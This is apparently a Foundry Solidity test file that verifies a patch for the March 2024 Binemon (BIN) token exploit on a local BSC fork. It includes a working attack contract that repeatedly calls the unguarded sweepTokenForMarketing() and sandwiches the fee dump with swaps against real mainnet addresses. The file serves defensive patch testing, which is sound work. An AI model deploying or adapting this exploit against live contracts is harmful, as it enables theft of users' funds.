// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Binemon (BIN, Mar 2024) sweep sandwich.
//
// The fix (patch/fix.diff): sweepTokenForMarketing() requires the caller to be the
// owner or addressForMarketing (the wallet that receives the sale proceeds). The
// patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/Binemon.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-03-Binemon_exp --match-path test/Binemon_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IBINMin is IERC20Min {
    function sweepTokenForMarketing() external;
    function owner() external view returns (address);
    function addressForMarketing() external view returns (address);
    function tokenForMarketing() external view returns (uint256);
    function sellFeeRate() external view returns (uint256);
}

interface IPairMin {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouterMin {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IBINMin constant BIN = IBINMin(0xe56842Ed550Ff2794F010738554db45E60730371);
IERC20Min constant WBNB = IERC20Min(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IRouterMin constant ROUTER = IRouterMin(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPairMin constant PAIR = IPairMin(0xe432afB7283A08Be24E9038C30CA6336A7cC8218);

function _swap(IERC20Min tokenIn, IERC20Min tokenOut, uint256 amountIn, address to) {
    address[] memory path = new address[](2);
    path[0] = address(tokenIn);
    path[1] = address(tokenOut);
    ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amountIn, 0, path, to, block.timestamp);
}

/// The test's `vm.startPrank(otherUser)` re-inflation buyer as its own contract,
/// so the whole attack runs as one call and reverts atomically on the patched code.
contract BinemonOtherUser {
    function buy() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        _swap(WBNB, BIN, WBNB.balanceOf(address(this)), address(this));
    }
}

/// The DeFiHackLabs attack from test/Binemon_exp.sol (testExploit), moved into a
/// contract so it can run against both versions.
contract BinemonAttacker {
    BinemonOtherUser public immutable otherUser;

    constructor(BinemonOtherUser otherUser_) {
        otherUser = otherUser_;
    }

    function run() external {
        WBNB.approve(address(ROUTER), type(uint256).max);
        BIN.approve(address(ROUTER), type(uint256).max);
        while (BIN.balanceOf(address(BIN)) > 1_000_000_000_000_000_000_000_000) {
            BIN.sweepTokenForMarketing();
        }
        _swap(WBNB, BIN, WBNB.balanceOf(address(this)), address(this)); // WBNBTOTOKEN
        otherUser.buy(); // other users buy in
        _swap(BIN, WBNB, BIN.balanceOf(address(this)), address(this)); // TOKENTOWBNB
    }
}

contract BinemonPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe56842ed550ff2794f010738554db45e60730371.hex";
    uint256 constant SEED = 1 ether;
    uint256 constant OTHER_USER_BUY = 10 ether;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 36_864_395 - 1);
        vm.label(address(BIN), "BIN");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(ROUTER), "Router");
        vm.label(address(PAIR), "BIN/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(address(BIN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttack() internal returns (BinemonAttacker attacker) {
        BinemonOtherUser otherUser = new BinemonOtherUser{salt: bytes32(uint256(1))}();
        attacker = new BinemonAttacker{salt: bytes32(uint256(2))}(otherUser);
        deal(address(WBNB), address(attacker), SEED);
        deal(address(WBNB), address(otherUser), OTHER_USER_BUY);
    }

    /// Control: on the original code the sweep sandwich nets the attacker ~0.208 WBNB.
    function test_vulnerable_sweepSandwichProfits() public {
        BinemonAttacker attacker = _deployAttack();
        uint256 pileBefore = BIN.balanceOf(address(BIN));
        attacker.run();
        uint256 out = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: BIN fee pile before", pileBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB after (seed 1)", out, 18);
        assertGt(out, SEED + 0.2 ether, "vulnerable: the sandwich should profit");
    }

    /// The patched contract: the same attack reverts on the first sweep; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BinemonAttacker attacker = _deployAttack();
        uint256 pileBefore = BIN.balanceOf(address(BIN));
        (uint112 r0Before, uint112 r1Before,) = PAIR.getReserves();

        vm.expectRevert(bytes("Binemon: caller cannot sweep"));
        attacker.run();

        (uint112 r0After, uint112 r1After,) = PAIR.getReserves();
        emit log_named_decimal_uint("patched: attacker WBNB after (seed 1)", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: BIN fee pile", BIN.balanceOf(address(BIN)), 18);
        emit log_named_decimal_uint("patched: pair WBNB reserve", r0After, 18);
        assertEq(WBNB.balanceOf(address(attacker)), SEED, "attacker makes no profit");
        assertEq(BIN.balanceOf(address(BIN)), pileBefore, "fee pile is not dumped");
        assertEq(r0After, r0Before, "pair WBNB reserve unchanged");
        assertEq(r1After, r1Before, "pair BIN reserve unchanged");
    }

    /// The marketing wallet can still convert the fee pile; strangers cannot.
    function test_patched_marketingWalletCanSweep() public {
        _applyPatch();
        assertEq(BIN.owner(), address(0), "ownership was renounced at the fork block");
        address marketing = BIN.addressForMarketing();
        uint256 lot = BIN.tokenForMarketing();
        uint256 pileBefore = BIN.balanceOf(address(BIN));
        uint256 bnbBefore = marketing.balance;

        vm.prank(makeAddr("stranger"));
        vm.expectRevert(bytes("Binemon: caller cannot sweep"));
        BIN.sweepTokenForMarketing();

        vm.prank(marketing);
        BIN.sweepTokenForMarketing();
        emit log_named_decimal_uint("patched: marketing wallet BNB received", marketing.balance - bnbBefore, 18);
        assertEq(BIN.balanceOf(address(BIN)), pileBefore - lot, "one lot sold");
        assertGt(marketing.balance, bnbBefore, "marketing wallet received BNB");
    }

    /// Ordinary trading is unchanged: a user buys and sells, the sell fee still accrues.
    function test_patched_tradingStillWorks() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(address(WBNB), user, 1 ether);
        vm.startPrank(user);
        WBNB.approve(address(ROUTER), type(uint256).max);
        BIN.approve(address(ROUTER), type(uint256).max);
        _swap(WBNB, BIN, 1 ether, user);
        uint256 bought = BIN.balanceOf(user);
        assertGt(bought, 0, "buy works");

        uint256 pileBefore = BIN.balanceOf(address(BIN));
        _swap(BIN, WBNB, bought, user);
        vm.stopPrank();
        assertEq(BIN.balanceOf(user), 0, "sell works");
        assertGt(WBNB.balanceOf(user), 0, "seller received WBNB");
        assertEq(
            BIN.balanceOf(address(BIN)) - pileBefore, bought * BIN.sellFeeRate() / 100, "sell fee accrues to the contract"
        );
    }
}
